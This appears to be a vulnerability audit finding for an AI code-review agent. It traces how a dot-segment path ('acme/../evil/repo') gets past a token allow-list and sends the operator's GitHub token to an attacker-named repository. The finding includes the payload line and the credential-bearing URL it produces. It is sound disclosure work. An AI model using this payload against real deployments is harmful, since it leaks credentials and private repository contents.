# VULN-006 — Dot-segment bypass of the token path allow-list (CWE-441)

> **NOT EXECUTED.** Read-only scan. `exploit_tests/test_vuln_006.py` was written
> but not invoked. Static trace over `/Users/schenksj/tmp/x/vulnhunter` @ `8c2e20a`.

| | |
|---|---|
| **Severity** | Medium |
| **CWE** | CWE-441 (Unintended Proxy or Intermediary / Confused Deputy) |
| **Sink** | `/Users/schenksj/tmp/x/vulnhunter/vulnhunter-agent/agent/_url.py:75` (guard) → `:123` (token attachment) |
| **Attacker** | AP-B — issue comment `repo_hint` |
| **Exploit test** | `exploit_tests/test_vuln_006.py` |

## 1. Attacker payload

Posted as an issue comment source-request:

```
repo_hint: https://github.com/acme/../evil/repo
```

Precondition: the operator has enabled the intended cross-repo feature, i.e.
`config.verify.token_path_prefixes` is non-empty or `repo_aliases` are configured,
such that `authorized_token_path_prefixes` yields `("acme",)`. On stock config the
tuple is empty (`config.py:283`; `config.example.toml:201-203` ships the aliases
commented out) and an empty iterable denies all token attachment — see §4.

## 2. Source → sink trace

```
1. ENTRY: attacker comment carries the hint.
   -> vulnhunter-agent/agent/verify_refs.py:182         repo_hint

2. Host allow-list: PASSES. The host really is github.com.
   -> vulnhunter-agent/agent/verify_resolve.py:63-100   resolve_repo_hint(...)
   -> vulnhunter-agent/agent/verify.py:909              allowed_hosts
      Only the HOST is compared. The path is not examined at this layer.

3. PROPAGATION to the clone helper with the operator's token and the prefix list.
   -> vulnhunter-agent/agent/verify.py:1015-1023        clone_additional_repo(url, ..., allowed_token_path_prefixes=...)
   -> vulnhunter-agent/agent/verify_resolve.py:148-155  shallow_clone(url, base_dir, github_token=..., allowed_token_path_prefixes=...)
   -> vulnhunter-agent/agent/clone.py:98-103            inject_token(repo_url, github_token, github_host, allowed_path_prefixes=...)

4. THE GUARD — and the defect. Normalization omits RFC-3986 dot-segment removal.
   -> vulnhunter-agent/agent/_url.py:116-118
        if allowed_path_prefixes is not None and not _path_is_authorized(parsed.path, allowed_path_prefixes):
            return repo_url
   -> vulnhunter-agent/agent/_url.py:51-60
        def _normalize_repo_path(path):
            p = path.strip("/")            # "acme/../evil/repo"
            if p.endswith(".git"): p = p[:-4]
            return p
        <-- strip("/") and a ".git" suffix strip. That is the ENTIRE normalization.
            No remove_dot_segments, no posixpath.normpath, no rejection of "..".
   -> vulnhunter-agent/agent/_url.py:70-77   SINK (the bypass decision)
        candidate = "acme/../evil/repo"
        prefix    = "acme"
        if candidate == prefix or candidate.startswith(prefix + "/"):
            return True                    <-- "acme/../evil/repo".startswith("acme/") is True

5. SINK: the operator's token is welded into the URL.
   -> vulnhunter-agent/agent/_url.py:123
        netloc = f"x-access-token:{token}@{parsed.hostname}"
   -> vulnhunter-agent/agent/_url.py:126
        return urlunparse(parsed._replace(netloc=netloc))
      Concrete value:
        https://x-access-token:ghs_<OPERATOR_TOKEN>@github.com/acme/../evil/repo

6. RESOLUTION: git / libcurl applies RFC-3986 §5.2.4 dot-segment removal that the
   guard did not, and the request goes out as:
        GET https://github.com/evil/repo   with Authorization: Basic <token>
   -> vulnhunter-agent/agent/clone.py:118-123  subprocess.run([git, "clone", "--depth", "1", "--", effective_url, target])
```

The guard and the consumer disagree about what the path means. The guard reads
`acme/../evil/repo` as *under acme*; git reads it as *evil*. The token is granted
on the first reading and spent on the second.

## 3. Observable effect

The operator's GitHub token is transmitted to an **attacker-named repository**.
Consequences, in order of severity:

1. **Credential disclosure.** `github.com/evil/repo` is a repo the attacker owns.
   Whether GitHub honours the basic-auth credential for a repo outside the token's
   scope or not, the token has left the trust boundary in the request.
2. **Private-repo exfiltration into the verifier's read root.** The same bypass
   reaches any path the guard would otherwise refuse — e.g.
   `https://github.com/acme/../acme-private/secrets` where `acme-private` is
   outside the authorized prefix. That clone lands in `state.additional_repos`
   (`verify.py:1021-1023`) and becomes a session read root
   (`verify_runner.py:148-151`); its contents can then surface in the verdict
   comment published to a public issue (VULN-007).

The guard is otherwise well-built — host equality, userinfo pre-emption,
empty-tuple deny-all are all correct. It normalizes the wrong way, and that single
omission voids it.

## 4. Reachability qualification

On stock configuration `allowed_token_path_prefixes` is the empty tuple, which
denies all token attachment, so the bypass is **conditional, not live by default**.
It goes live the moment an operator enables the cross-repo feature the code was
written to support — a documented, supported configuration. That is why this
stands at Medium rather than being dismissed: the guard exists precisely to make
that configuration safe, and it does not.

---

**Exploit test:** [`exploit_tests/test_vuln_006.py`](../exploit_tests/test_vuln_006.py) — NOT RUN (read-only scan) · **Back to:** [Audit report](../README.md)
